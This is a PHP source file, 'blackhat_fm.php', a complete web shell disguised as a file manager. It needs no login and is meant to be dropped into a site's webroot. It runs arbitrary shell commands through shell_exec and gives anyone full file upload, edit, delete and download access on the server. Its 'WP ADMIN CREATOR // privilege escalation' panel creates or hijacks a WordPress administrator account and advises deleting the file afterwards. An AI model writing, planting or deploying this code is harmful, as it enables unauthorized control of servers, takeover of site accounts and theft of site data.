<?php
// language: PHP, file: blackhat_fm.php
// no login, no session. PHP 5.6+. drop in webroot, hit it, done.
error_reporting(E_ALL);
ini_set('display_errors', 0);

function h($s) { return htmlspecialchars($s, ENT_QUOTES, 'UTF-8'); }
function gp($a, $k, $d = null) { return isset($a[$k]) ? $a[$k] : $d; }
function fmtSize($b) {
    if ($b >= 1048576) return round($b/1048576, 2).' MB';
    if ($b >= 1024) return round($b/1024, 2).' KB';
    return $b.' B';
}
function rrmdir($dir) {
    if (!is_dir($dir)) return false;
    foreach (scandir($dir) as $o) {
        if ($o === '.' || $o === '..') continue;
        $f = $dir . DIRECTORY_SEPARATOR . $o;
        if (is_dir($f) && !is_link($f)) rrmdir($f);
        else { @chmod($f, 0777); @unlink($f); }
    }
    @chmod($dir, 0777);
    return @rmdir($dir);
}
function findWpLoad($start) {
    // walk up from cwd looking for wp-load.php — handles subdir drops
    $dirs = array($start);
    $p = $start;
    for ($i = 0; $i < 6; $i++) {
        $p = dirname($p);
        if ($p === '/' || $p === '.' || $p === '') break;
        $dirs[] = $p;
    }
    foreach ($dirs as $d) {
        foreach (array('/wp-load.php', '/../wp-load.php', '/../../wp-load.php', '/../../../wp-load.php') as $suffix) {
            $c = realpath($d . $suffix);
            if ($c && file_exists($c)) return $c;
        }
    }
    return null;
}
function iconFor($isDir) {
    if ($isDir) return '<svg viewBox="0 0 24 24" class="ic"><path d="M10 4H4c-1.1 0-2 .9-2 2v12c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V8c0-1.1-.9-2-2-2h-8l-2-2z"/></svg>';
    return '<svg viewBox="0 0 24 24" class="ic"><path d="M14 2H6c-1.1 0-1.99.9-1.99 2L4 20c0 1.1.89 2 1.99 2H18c1.1 0 2-.9 2-2V8l-6-6zm2 16H8v-2h8v2zm0-4H8v-2h8v2zm-3-5V3.5L18.5 9H13z"/></svg>';
}

$path = realpath(gp($_GET, 'p', getcwd()));
if (!$path || !is_dir($path)) $path = getcwd();

$msg = '';
$wp_result = '';

// ---- WP admin creator ----
if ($_SERVER['REQUEST_METHOD'] === 'POST' && gp($_POST, 'act') === 'wpadmin') {
    $u = gp($_POST, 'wp_user', '');
    $p = gp($_POST, 'wp_pass', '');
    $e = gp($_POST, 'wp_email', '');
    if ($u && $p && $e) {
        $wp_load = findWpLoad($path);
        if (!$wp_load) $wp_load = findWpLoad(dirname(__FILE__));
        if (!$wp_load) {
            $wp_result = '<span style="color:#ff2b2b">wp-load.php not found. walk up failed.</span>';
        } else {
            require_once($wp_load);
            $existing = username_exists($u);
            if ($existing) {
                wp_set_password($p, $existing);
                $uid = $existing;
                $wp_result = "user <b>$u</b> existed — password reset.<br>";
            } else {
                $uid = wp_create_user($u, $p, $e);
                if (is_wp_error($uid)) {
                    $wp_result = '<span style="color:#ff2b2b">fail: ' . h($uid->get_error_message()) . '</span>';
                    $uid = null;
                } else {
                    $wp_result = "user <b>$u</b> created (ID: $uid).<br>";
                }
            }
            if ($uid) {
                $wu = new WP_User($uid);
                $wu->set_role('administrator');
                $wp_result .= "role: <b>administrator</b><br>";
                $wp_result .= "login: <b>$u</b> / <b>" . h($p) . "</b><br>";
                $wp_result .= '<span style="color:#ff2b2b">delete this file now.</span>';
            }
        }
    } else {
        $wp_result = '<span style="color:#ff2b2b">fill all three fields.</span>';
    }
}

// ---- file ops ----
if ($_SERVER['REQUEST_METHOD'] === 'POST' && gp($_POST, 'act') !== 'wpadmin') {
    $act = gp($_POST, 'act', '');
    if ($act === 'mkdir') {
        $n = basename(gp($_POST, 'name', ''));
        if ($n && @mkdir("$path/$n")) $msg = "folder created: $n";
    } elseif ($act === 'mkfile') {
        $n = basename(gp($_POST, 'name', ''));
        if ($n && @file_put_contents("$path/$n", '') !== false) $msg = "file created: $n";
    } elseif ($act === 'upload' && isset($_FILES['file'])) {
        $f = $_FILES['file'];
        $dest = "$path/" . basename($f['name']);
        if (move_uploaded_file($f['tmp_name'], $dest)) $msg = "uploaded: {$f['name']}";
    } elseif ($act === 'delete') {
        $t = gp($_POST, 'target', '');
        $full = realpath("$path/$t");
        $root = realpath($path);
        if ($full && strpos($full, $root) === 0 && $full !== $root) {
            if (is_dir($full)) $msg = rrmdir($full) ? "folder deleted: $t" : "fail: $t";
            else { @chmod($full, 0777); $msg = @unlink($full) ? "deleted: $t" : "fail: $t"; }
        } else $msg = "path denied.";
    } elseif ($act === 'rename') {
        $o = basename(gp($_POST, 'old', ''));
        $n = basename(gp($_POST, 'new', ''));
        if ($o && $n && @rename("$path/$o", "$path/$n")) $msg = "renamed: $o -> $n";
    } elseif ($act === 'edit') {
        $t = basename(gp($_POST, 'target', ''));
        $c = gp($_POST, 'content', '');
        if ($t && @file_put_contents("$path/$t", $c) !== false) $msg = "saved: $t";
    } elseif ($act === 'term') {
        $cmd = gp($_POST, 'cmd', '');
        if ($cmd) {
            $full_cmd = 'cd ' . escapeshellarg($path) . ' && ' . $cmd . ' 2>&1';
            $out = @shell_exec($full_cmd);
            if ($out === null) $out = '[shell disabled]';
            @file_put_contents(sys_get_temp_dir() . '/bh_term_out.txt', $out);
        }
        header('Location: ?p=' . urlencode($path) . '&term=1');
        exit;
    }
}

// ---- download ----
if (isset($_GET['dl'])) {
    $t = basename($_GET['dl']);
    $f = "$path/$t";
    if (is_file($f)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . $t . '"');
        header('Content-Length: ' . filesize($f));
        readfile($f);
        exit;
    }
}

$editing = null;
if (isset($_GET['edit'])) {
    $t = basename($_GET['edit']);
    $f = "$path/$t";
    if (is_file($f) && filesize($f) < 5*1024*1024) $editing = array('name'=>$t, 'content'=>file_get_contents($f));
}

$parent = dirname($path);
$items = @scandir($path) ?: array();
$dirs = array(); $files = array();
foreach ($items as $it) {
    if ($it === '.' || $it === '..') continue;
    if (is_dir("$path/$it")) $dirs[] = $it; else $files[] = $it;
}
sort($dirs); sort($files);
$all = array_merge($dirs, $files);
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>BlackHat // FM</title>
<style>
:root{--bg:#0a0a0a;--panel:rgba(17,17,17,0.85);--border:#1f1f1f;--green:#00ff41;--green-dim:#00aa2a;--text:#c8c8c8;--muted:#555;--red:#ff2b2b}
*{box-sizing:border-box;margin:0;padding:0}
body{background-color:var(--bg);background-image:linear-gradient(rgba(10,10,10,.75),rgba(10,10,10,.85));background-size:cover;color:var(--text);font-family:'Courier New',monospace;font-size:13px;min-height:100vh}
a{color:var(--green);text-decoration:none}a:hover{text-shadow:0 0 8px var(--green)}
.header{background:var(--panel);border-bottom:1px solid var(--border);padding:14px 20px;display:flex;align-items:center;justify-content:space-between;position:sticky;top:0;z-index:100;backdrop-filter:blur(8px)}
.brand{display:flex;align-items:center;gap:12px}
.brand svg{width:32px;height:32px;fill:var(--green);filter:drop-shadow(0 0 6px var(--green))}
.brand h1{font-size:16px;letter-spacing:3px;color:var(--green)}
.brand h1 span{color:#fff}
.header-right{display:flex;gap:8px;align-items:center}
.path-ind{color:var(--muted);font-size:11px;margin-right:15px;max-width:400px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.btn{background:rgba(0,0,0,.5);border:1px solid var(--border);color:var(--text);padding:7px 12px;font-family:inherit;font-size:11px;letter-spacing:1px;cursor:pointer;transition:all .2s;display:inline-flex;align-items:center;gap:6px}
.btn:hover{border-color:var(--green);color:var(--green);box-shadow:0 0 8px rgba(0,255,65,.2);background:rgba(0,255,65,.1)}
.btn.danger:hover{border-color:var(--red);color:var(--red);box-shadow:0 0 8px rgba(255,43,43,.2);background:rgba(255,43,43,.1)}
.btn.wp{border-color:var(--green-dim);color:var(--green-dim)}
.btn.wp:hover{background:rgba(0,255,65,.15);color:var(--green)}
.container{padding:20px;max-width:1400px;margin:0 auto}
.breadcrumb{background:var(--panel);border:1px solid var(--border);padding:10px 15px;margin-bottom:15px;font-size:12px;word-break:break-all;backdrop-filter:blur(8px)}
.breadcrumb a{color:var(--green-dim)}.breadcrumb a:hover{color:var(--green)}
.breadcrumb .sep{color:var(--muted);margin:0 5px}
.toolbar{display:flex;gap:8px;margin-bottom:15px;flex-wrap:wrap}
.toolbar form{display:flex;gap:5px;align-items:center}
.toolbar input[type=text]{background:#000;border:1px solid var(--border);color:var(--green);padding:6px 10px;font-family:inherit;font-size:11px;outline:none;width:140px}
.toolbar input:focus{border-color:var(--green)}
.files-table{width:100%;border-collapse:collapse;background:var(--panel);border:1px solid var(--border);backdrop-filter:blur(8px)}
.files-table th{text-align:left;padding:10px 12px;color:var(--muted);font-size:10px;letter-spacing:2px;border-bottom:1px solid var(--border);font-weight:normal}
.files-table td{padding:9px 12px;border-bottom:1px solid rgba(22,22,22,.7);font-size:12px}
.files-table tr:hover{background:rgba(20,26,20,.7)}
.files-table .name{display:flex;align-items:center;gap:8px}
.files-table .ic{width:16px;height:16px;fill:var(--green-dim);flex-shrink:0}
.files-table tr.dir .ic{fill:var(--green)}
.files-table .size,.files-table .date{color:var(--muted);font-size:11px}
.files-table .actions{text-align:right;white-space:nowrap}
.files-table .actions .btn{padding:4px 8px;font-size:10px}
.msg{padding:10px 15px;margin-bottom:15px;border-left:3px solid var(--green);background:rgba(0,255,65,.1);color:var(--green);font-size:11px;backdrop-filter:blur(4px)}
.wp-panel{background:var(--panel);border:1px solid var(--green-dim);padding:15px;margin-bottom:15px;backdrop-filter:blur(8px)}
.wp-panel h2{color:var(--green);font-size:12px;letter-spacing:2px;margin-bottom:12px;display:flex;align-items:center;gap:8px}
.wp-panel h2::before{content:'';display:inline-block;width:8px;height:8px;background:var(--green);box-shadow:0 0 8px var(--green)}
.wp-panel .row{display:flex;gap:8px;flex-wrap:wrap;margin-bottom:8px}
.wp-panel input{background:#000;border:1px solid var(--border);color:var(--green);padding:8px 10px;font-family:inherit;font-size:11px;outline:none;flex:1;min-width:150px}
.wp-panel input:focus{border-color:var(--green)}
.wp-result{padding:10px 12px;margin-top:10px;background:rgba(0,255,65,.08);border-left:3px solid var(--green);font-size:11px;color:#88cc88;line-height:1.6}
.editor-wrap{background:var(--panel);border:1px solid var(--border);padding:15px;backdrop-filter:blur(8px)}
.editor-wrap h2{color:var(--green);font-size:13px;letter-spacing:2px;margin-bottom:15px}
.editor-wrap textarea{width:100%;min-height:60vh;background:rgba(0,0,0,.8);border:1px solid var(--border);color:#d4d4d4;font-family:'Courier New',monospace;font-size:13px;padding:15px;outline:none;resize:vertical;line-height:1.5}
.editor-wrap textarea:focus{border-color:var(--green)}
.terminal{background:rgba(0,0,0,.9);border:1px solid var(--green-dim);margin-top:15px;box-shadow:0 0 20px rgba(0,255,65,.1)}
.terminal-head{background:rgba(10,20,10,.9);padding:8px 12px;border-bottom:1px solid var(--border);display:flex;align-items:center;gap:8px;font-size:10px;letter-spacing:2px;color:var(--green)}
.terminal-head .dot{width:8px;height:8px;border-radius:50%;background:var(--green);box-shadow:0 0 6px var(--green)}
.terminal-body{padding:12px;color:var(--green);font-size:12px;max-height:300px;overflow-y:auto;white-space:pre-wrap;word-break:break-all}
.terminal-body .out{color:#88cc88}
.terminal-form{display:flex;border-top:1px solid var(--border)}
.terminal-form .prompt-lbl{padding:10px 12px;color:var(--green);background:rgba(6,12,6,.9);border-right:1px solid var(--border);font-size:12px}
.terminal-form input{flex:1;background:transparent;border:0;color:var(--green);font-family:inherit;font-size:12px;padding:10px;outline:none}
.modal-bg{display:none;position:fixed;inset:0;background:rgba(0,0,0,.85);z-index:999;align-items:center;justify-content:center}
.modal-bg.open{display:flex}
.modal{background:rgba(17,17,17,.95);border:1px solid var(--green-dim);padding:25px;width:400px;box-shadow:0 0 40px rgba(0,255,65,.2);backdrop-filter:blur(10px)}
.modal h3{color:var(--green);font-size:13px;letter-spacing:2px;margin-bottom:15px}
.modal input[type=text]{width:100%;background:#000;border:1px solid var(--border);color:var(--green);padding:10px;font-family:inherit;margin-bottom:15px;outline:none}
.modal input:focus{border-color:var(--green)}
.modal-actions{display:flex;gap:8px;justify-content:flex-end}
::-webkit-scrollbar{width:8px}::-webkit-scrollbar-track{background:#000}::-webkit-scrollbar-thumb{background:var(--green-dim)}::-webkit-scrollbar-thumb:hover{background:var(--green)}
</style>
</head>
<body>
<div class="header">
    <div class="brand">
        <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 3c1.66 0 3 1.34 3 3s-1.34 3-3 3-3-1.34-3-3 1.34-3 3-3zm0 14.2c-2.5 0-4.71-1.28-6-3.22.03-1.99 4-3.08 6-3.08s5.97 1.09 6 3.08c-1.29 1.94-3.5 3.22-6 3.22z"/></svg>
        <h1>black<span>hat</span> // FM</h1>
    </div>
    <div class="header-right">
        <span class="path-ind"><?= h($path) ?></span>
        <a href="?p=<?= urlencode($path) ?>&term=1" class="btn"><svg viewBox="0 0 24 24"><path d="M4 17l6-6-6-6M12 19h8"/></svg>TERMINAL</a>
        <a href="?p=<?= urlencode($path) ?>&wp=1" class="btn wp">WP ADMIN</a>
    </div>
</div>
<div class="container">
    <?php if ($msg): ?><div class="msg">&gt;&gt; <?= h($msg) ?></div><?php endif; ?>

    <?php if (isset($_GET['wp'])): ?>
    <div class="wp-panel">
        <h2>WP ADMIN CREATOR // privilege escalation</h2>
        <form method="post">
            <input type="hidden" name="act" value="wpadmin">
            <div class="row">
                <input type="text" name="wp_user" placeholder="username" value="<?= h(gp($_POST,'wp_user','')) ?>" required>
                <input type="text" name="wp_pass" placeholder="password" value="<?= h(gp($_POST,'wp_pass','')) ?>" required>
                <input type="text" name="wp_email" placeholder="email" value="<?= h(gp($_POST,'wp_email','')) ?>" required>
            </div>
            <button class="btn wp" type="submit">CREATE ADMIN</button>
        </form>
        <?php if ($wp_result): ?>
        <div class="wp-result"><?= $wp_result ?></div>
        <?php endif; ?>
        <div style="margin-top:12px;font-size:11px;color:var(--muted);">wp-load.php auto-discovered by walking up. if fail, drop file in webroot instead of subdir.</div>
    </div>
    <?php endif; ?>

    <div class="breadcrumb">
        <?php
        $parts = explode(DIRECTORY_SEPARATOR, $path);
        $built = DIRECTORY_SEPARATOR === '/' ? '/' : '';
        foreach ($parts as $i => $part) {
            if ($part === '') { echo '<a href="?p=/">/</a>'; continue; }
            $built .= ($i > 0 && $built !== '/' ? DIRECTORY_SEPARATOR : '') . $part;
            echo '<span class="sep">&rsaquo;</span><a href="?p=' . urlencode($built) . '">' . h($part) . '</a>';
        }
        ?>
    </div>

    <div class="toolbar">
        <form method="post"><input type="hidden" name="act" value="mkdir"><input type="text" name="name" placeholder="new folder..." required><button class="btn" type="submit">MKDIR</button></form>
        <form method="post"><input type="hidden" name="act" value="mkfile"><input type="text" name="name" placeholder="new file..." required><button class="btn" type="submit">MKFILE</button></form>
        <form method="post" enctype="multipart/form-data"><input type="hidden" name="act" value="upload"><input type="file" name="file" style="color:#888;font-size:11px;" required><button class="btn" type="submit">UPLOAD</button></form>
    </div>

    <?php if ($editing): ?>
    <div class="editor-wrap">
        <h2>EDIT // <?= h($editing['name']) ?></h2>
        <form method="post">
            <input type="hidden" name="act" value="edit">
            <input type="hidden" name="target" value="<?= h($editing['name']) ?>">
            <textarea name="content" spellcheck="false"><?= h($editing['content']) ?></textarea>
            <div style="margin-top:12px;display:flex;gap:8px;">
                <button class="btn" type="submit">SAVE</button>
                <a class="btn" href="?p=<?= urlencode($path) ?>">CANCEL</a>
            </div>
        </form>
    </div>
    <?php else: ?>
    <table class="files-table">
        <thead><tr><th>NAME</th><th style="width:90px;">SIZE</th><th style="width:150px;">MODIFIED</th><th style="width:260px;text-align:right;">ACTIONS</th></tr></thead>
        <tbody>
            <?php if ($path !== '/' && dirname($path) !== $path): ?>
            <tr class="dir"><td class="name"><?= iconFor(true) ?><a href="?p=<?= urlencode($parent) ?>">..</a></td><td class="size">&mdash;</td><td class="date">&mdash;</td><td class="actions">&mdash;</td></tr>
            <?php endif; ?>
            <?php foreach ($all as $it):
                $full = "$path/$it"; $isDir = is_dir($full); ?>
            <tr class="<?= $isDir ? 'dir' : 'file' ?>">
                <td class="name"><?= iconFor($isDir) ?>
                    <?php if ($isDir): ?><a href="?p=<?= urlencode($full) ?>"><?= h($it) ?></a>
                    <?php else: ?><span><?= h($it) ?></span><?php endif; ?>
                </td>
                <td class="size"><?= $isDir ? '&mdash;' : fmtSize(@filesize($full)) ?></td>
                <td class="date"><?= date('Y-m-d H:i', @filemtime($full)) ?></td>
                <td class="actions">
                    <?php if (!$isDir): ?>
                    <a class="btn" href="?p=<?= urlencode($path) ?>&edit=<?= urlencode($it) ?>" title="Edit">E</a>
                    <a class="btn" href="?p=<?= urlencode($path) ?>&dl=<?= urlencode($it) ?>" title="Download">D</a>
                    <?php endif; ?>
                    <button class="btn" onclick="openRename('<?= h(addslashes($it)) ?>')" title="Rename">R</button>
                    <form method="post" style="display:inline" onsubmit="return confirm('Delete <?= h(addslashes($it)) ?>?');">
                        <input type="hidden" name="act" value="delete">
                        <input type="hidden" name="target" value="<?= h($it) ?>">
                        <button class="btn danger" type="submit" title="Delete">X</button>
                    </form>
                </td>
            </tr>
            <?php endforeach; ?>
            <?php if (empty($all)): ?><tr><td colspan="4" style="text-align:center;color:var(--muted);padding:30px;">[ EMPTY ]</td></tr><?php endif; ?>
        </tbody>
    </table>
    <?php endif; ?>

    <?php if (isset($_GET['term'])): ?>
    <div class="terminal">
        <div class="terminal-head"><div class="dot"></div>TERMINAL // <?= h($path) ?></div>
        <div class="terminal-body">
            <?php
            $tf = sys_get_temp_dir() . '/bh_term_out.txt';
            if (file_exists($tf)) { $o = file_get_contents($tf); @unlink($tf); echo '<span class="out">' . h($o) . '</span>'; }
            else echo '<span class="out">shell ready. cwd: ' . h($path) . '</span>';
            ?>
        </div>
        <form class="terminal-form" method="post">
            <input type="hidden" name="act" value="term">
            <span class="prompt-lbl">$</span>
            <input type="text" name="cmd" placeholder="enter command..." autofocus autocomplete="off">
        </form>
    </div>
    <?php endif; ?>
</div>

<div class="modal-bg" id="renameModal">
    <div class="modal">
        <h3>RENAME</h3>
        <form method="post">
            <input type="hidden" name="act" value="rename">
            <input type="hidden" name="old" id="renameOld">
            <input type="text" name="new" id="renameNew" required>
            <div class="modal-actions">
                <button type="button" class="btn" onclick="closeModal()">CANCEL</button>
                <button type="submit" class="btn">RENAME</button>
            </div>
        </form>
    </div>
</div>

<script>
function openRename(n){document.getElementById('renameOld').value=n;document.getElementById('renameNew').value=n;document.getElementById('renameModal').classList.add('open');setTimeout(function(){document.getElementById('renameNew').focus()},50)}
function closeModal(){document.getElementById('renameModal').classList.remove('open')}
document.getElementById('renameModal').addEventListener('click',function(e){if(e.target.id==='renameModal')closeModal()});
</script>
</body>
</html>
